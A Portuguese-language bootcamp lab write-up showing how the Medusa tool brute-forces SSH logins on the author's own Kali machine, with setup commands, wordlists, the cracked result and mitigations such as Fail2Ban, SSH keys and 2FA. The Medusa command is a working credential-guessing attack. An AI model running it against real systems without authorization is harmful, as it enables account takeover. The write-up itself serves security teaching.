# Simulando um Ataque de Brute Force com Medusa e Kali Linux

> Desafio de projeto — Bootcamp Santander Cibersegurança (DIO)

## 1. Objetivo
Este projeto demonstra, na prática, como usar a ferramenta **Medusa** no **Kali Linux** para
simular um ataque de força bruta contra um serviço SSH e, a partir disso, entender por que
senhas fracas são perigosas e como se proteger desse tipo de ataque.

## 2. Ambiente utilizado
- **Host:** Windows 11 + Oracle VirtualBox 7.2.8
- **VM:** Kali Linux 2026.2
- **Serviço-alvo:** SSH (porta 22) rodando na própria VM (`127.0.0.1`)
- **Rede:** NAT — o alvo é a própria máquina, nada sai para a rede externa (ambiente controlado)

Usei o **SSH local** em vez do Metasploitable para tornar o ambiente de testes mais leve, rápido
e direto, focando na prática da ferramenta de ataque sem precisar configurar ou virtualizar uma
segunda máquina mais pesada.

## 3. Preparação do laboratório
Passos executados na VM Kali:
```bash
# usuário-alvo com senha fraca (proposital, só no lab)
sudo useradd -m -s /bin/bash vitima
echo 'vitima:qwerty123' | sudo chpasswd

# serviço SSH ativo, aceitando senha
sudo systemctl enable --now ssh

# wordlists
printf 'admin\nroot\nvitima\nteste\n' > usuarios.txt
printf '123456\nsenha\nadmin\nqwerty123\nkali\nletmein\n' > senhas.txt
```
Em resumo: crio um usuário de teste (`vitima`) com uma senha fraca de propósito, deixo o serviço
SSH no ar aceitando login por senha e monto duas listas — uma de usuários e outra de senhas comuns —
que o Medusa vai testar.

## 4. Execução do ataque
```bash
medusa -h 127.0.0.1 -U usuarios.txt -P senhas.txt -M ssh -t 1 -O resultado.txt
```
- `-h` alvo · `-U` lista de usuários · `-P` lista de senhas · `-M` módulo (ssh) · `-t` conexões simultâneas · `-O` salva a saída
- **Use `-t 1`:** com muitas conexões paralelas o SSH derruba as tentativas.

![Medusa ACCOUNT FOUND](images/medusa-account-found.png)

## 5. Resultado
O Medusa encontrou a credencial válida:
```
ACCOUNT FOUND: [ssh] Host: 127.0.0.1 User: vitima Password: qwerty123 [SUCCESS]
```
Ou seja, a senha fraca foi descoberta por tentativa e erro. O que mais chamou atenção foi a
**velocidade absurda** com que uma senha simples e comum foi descoberta, mostrando que depender
apenas de senhas curtas deixa o sistema totalmente vulnerável.

> **O que é um ataque de força bruta:** uma técnica automatizada de tentativa e erro que testa
> milhares de combinações de usuários e senhas em alta velocidade até encontrar a credencial
> correta para invadir um sistema.

## 6. Como se proteger (mitigação)
- **Bloqueio após tentativas falhas (ex: Fail2Ban):** impede que um script continue testando
  senhas infinitamente, bloqueando o IP atacante.
- **Uso de chaves SSH em vez de senhas:** elimina praticamente o risco de força bruta tradicional,
  já que exige um arquivo criptográfico específico para autenticar (e permite desativar o
  `PasswordAuthentication` no SSH).
- **Autenticação em dois fatores (2FA) e senhas fortes:** garantem uma camada extra de proteção
  mesmo que a senha principal seja descoberta.

## 7. Aprendizados
Entendi na prática como ferramentas automatizadas exploram falhas básicas de configuração e a
importância de aplicar boas práticas de defesa desde o início — como desativar o login por senha
no SSH ou usar bloqueio de tentativas. O exercício deixa claro que a segurança começa em detalhes
simples, como não usar senhas fracas.

> ⚠️ **Uso ético:** todos os testes foram feitos contra a própria máquina (`127.0.0.1`), em
> ambiente isolado e controlado. Executar ataques de força bruta contra sistemas de terceiros sem
> autorização é crime.

---
### Arquivos deste repositório
- `usuarios.txt`, `senhas.txt` — wordlists usadas
- `resultado.txt` — saída do Medusa
- `lab-setup.sh` — script que prepara o laboratório
